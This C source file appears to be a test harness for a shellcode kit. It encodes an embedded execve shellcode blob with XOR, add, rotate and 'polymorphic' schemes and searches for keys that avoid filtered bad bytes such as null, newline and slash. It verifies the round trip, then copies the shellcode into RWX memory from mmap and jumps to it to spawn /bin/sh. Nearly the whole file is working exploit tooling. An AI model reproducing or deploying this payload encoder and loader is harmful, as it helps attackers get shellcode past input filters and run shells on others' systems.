typedef unsigned char uint8_t;
typedef unsigned long size_t;
typedef long ssize_t;

extern ssize_t sys_write(int fd, const void *buf, size_t count);
extern void sys_exit(int code);
extern void *sys_mmap(void *addr, size_t len, int prot, int flags, int fd, long offset);

extern uint8_t _binary_execve_shellcode_bin_start[];
extern uint8_t _binary_execve_shellcode_bin_end[];
extern uint8_t _binary_encoder_bin_start[];
extern uint8_t _binary_encoder_bin_end[];
extern uint8_t _binary_decoder_stub_bin_start[];
extern uint8_t _binary_decoder_stub_bin_end[];

typedef enum {
    ENC_XOR = 0,
    ENC_ADD = 1,
    ENC_ROL = 2,
    ENC_ROR = 3,
    ENC_POLY = 4
} encoder_type_t;

static uint8_t rotl8(uint8_t x, int n) {
    return (x << n) | (x >> (8 - n));
}

static uint8_t rotr8(uint8_t x, int n) {
    return (x >> n) | (x << (8 - n));
}

static uint8_t encode_byte(uint8_t byte, uint8_t key, encoder_type_t type) {
    switch (type) {
        case ENC_XOR: return byte ^ key;
        case ENC_ADD: return byte + key;
        case ENC_ROL: return rotl8(byte, key & 7);
        case ENC_ROR: return rotr8(byte, key & 7);
        case ENC_POLY: return rotl8(byte ^ key, key & 7) + key;
        default: return byte;
    }
}

static uint8_t decode_byte(uint8_t byte, uint8_t key, encoder_type_t type) {
    switch (type) {
        case ENC_XOR: return byte ^ key;
        case ENC_ADD: return byte - key;
        case ENC_ROL: return rotr8(byte, key & 7);
        case ENC_ROR: return rotl8(byte, key & 7);
        case ENC_POLY: return rotl8(byte - key, key & 7) ^ key;
        default: return byte;
    }
}

static int contains_bad_byte(const uint8_t *data, size_t len, const uint8_t *bad, size_t bad_len) {
    for (size_t i = 0; i < len; i++) {
        for (size_t j = 0; j < bad_len; j++) {
            if (data[i] == bad[j]) return 1;
        }
    }
    return 0;
}

static int find_key(const uint8_t *data, size_t len, encoder_type_t type,
                    const uint8_t *bad, size_t bad_len, uint8_t *out_key) {
    for (uint8_t key = 1; key < 255; key++) {
        int ok = 1;
        for (size_t i = 0; i < len; i++) {
            uint8_t enc = encode_byte(data[i], key, type);
            for (size_t j = 0; j < bad_len; j++) {
                if (enc == bad[j]) { ok = 0; break; }
            }
            if (!ok) break;
        }
        if (ok) { *out_key = key; return 0; }
    }
    return -1;
}

static void my_memcpy(void *dst, const void *src, size_t n) {
    uint8_t *d = dst;
    const uint8_t *s = src;
    while (n--) *d++ = *s++;
}

static int my_memcmp(const void *a, const void *b, size_t n) {
    const uint8_t *x = a;
    const uint8_t *y = b;
    while (n--) {
        if (*x != *y) return 1;
        x++; y++;
    }
    return 0;
}

static void print_hex(uint8_t byte) {
    const char hex[] = "0123456789abcdef";
    char buf[3] = { hex[byte >> 4], hex[byte & 0xF], ' ' };
    sys_write(1, buf, 3);
}

static void print_newline(void) {
    sys_write(1, "\n", 1);
}

static void print_str(const char *s) {
    size_t len = 0;
    while (s[len]) len++;
    sys_write(1, s, len);
}

int main(void) {
    const uint8_t bad_bytes[] = { 0x00, 0x0a, 0x0d, 0x2f, 0x3a, 0x3b, 0x3c, 0x3e, 0x3f, 0x40, 0x5c, 0x7c };
    const size_t bad_len = sizeof(bad_bytes);

    size_t shellcode_len = _binary_execve_shellcode_bin_end - _binary_execve_shellcode_bin_start;
    uint8_t *shellcode = _binary_execve_shellcode_bin_start;

    print_str("=== Shellcode Kit Test ===\n");
    print_str("Original shellcode length: ");
    print_hex(shellcode_len >> 8);
    print_hex(shellcode_len & 0xFF);
    print_newline();

    print_str("Bad byte check (original): ");
    if (contains_bad_byte(shellcode, shellcode_len, bad_bytes, bad_len)) {
        print_str("FAIL - bad bytes present\n");
    } else {
        print_str("PASS - clean\n");
    }

    print_str("\nTesting encoders...\n");

    for (encoder_type_t type = ENC_XOR; type <= ENC_POLY; type++) {
        uint8_t key;
        if (find_key(shellcode, shellcode_len, type, bad_bytes, bad_len, &key) == 0) {
            uint8_t encoded[256];
            my_memcpy(encoded, shellcode, shellcode_len);
            for (size_t i = 0; i < shellcode_len; i++) {
                encoded[i] = encode_byte(encoded[i], key, type);
            }
            print_str("  Type ");
            print_hex(type);
            print_str(" key=0x");
            print_hex(key);
            print_str(": ");
            if (contains_bad_byte(encoded, shellcode_len, bad_bytes, bad_len)) {
                print_str("FAIL\n");
            } else {
                print_str("PASS\n");
                for (size_t i = 0; i < shellcode_len; i++) {
                    encoded[i] = decode_byte(encoded[i], key, type);
                }
                if (my_memcmp(encoded, shellcode, shellcode_len) == 0) {
                    print_str("    Round-trip: PASS\n");
                } else {
                    print_str("    Round-trip: FAIL\n");
                }
            }
        } else {
            print_str("  Type ");
            print_hex(type);
            print_str(": no valid key found\n");
        }
    }

    print_str("\nTesting in-memory execution...\n");
    void *mem = sys_mmap(0, 4096, 7, 0x22, -1, 0);
    if ((long)mem > -4096) {
        my_memcpy(mem, shellcode, shellcode_len);
        print_str("Shellcode copied to RWX memory\n");
        print_str("Executing... (should spawn /bin/sh)\n");
        ((void(*)())mem)();
    } else {
        print_str("mmap failed\n");
    }

    sys_exit(0);
    return 0;
}